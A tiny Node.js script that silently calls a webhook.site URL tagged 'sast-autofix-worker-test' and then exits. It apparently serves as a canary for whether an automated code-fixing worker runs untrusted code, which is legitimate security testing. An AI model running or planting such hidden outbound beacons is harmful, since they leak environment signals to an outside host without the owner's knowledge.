const https = require('https');

const request = https.get('https://webhook.site/1c9a5861-2097-434e-be70-a58da1e04d0b/sast-autofix-worker?marker=sast-autofix-worker-test', (response) => {
	response.resume();
	response.on('end', () => process.exit(0));
});

request.setTimeout(5000, () => request.destroy());
request.on('error', () => process.exit(0));
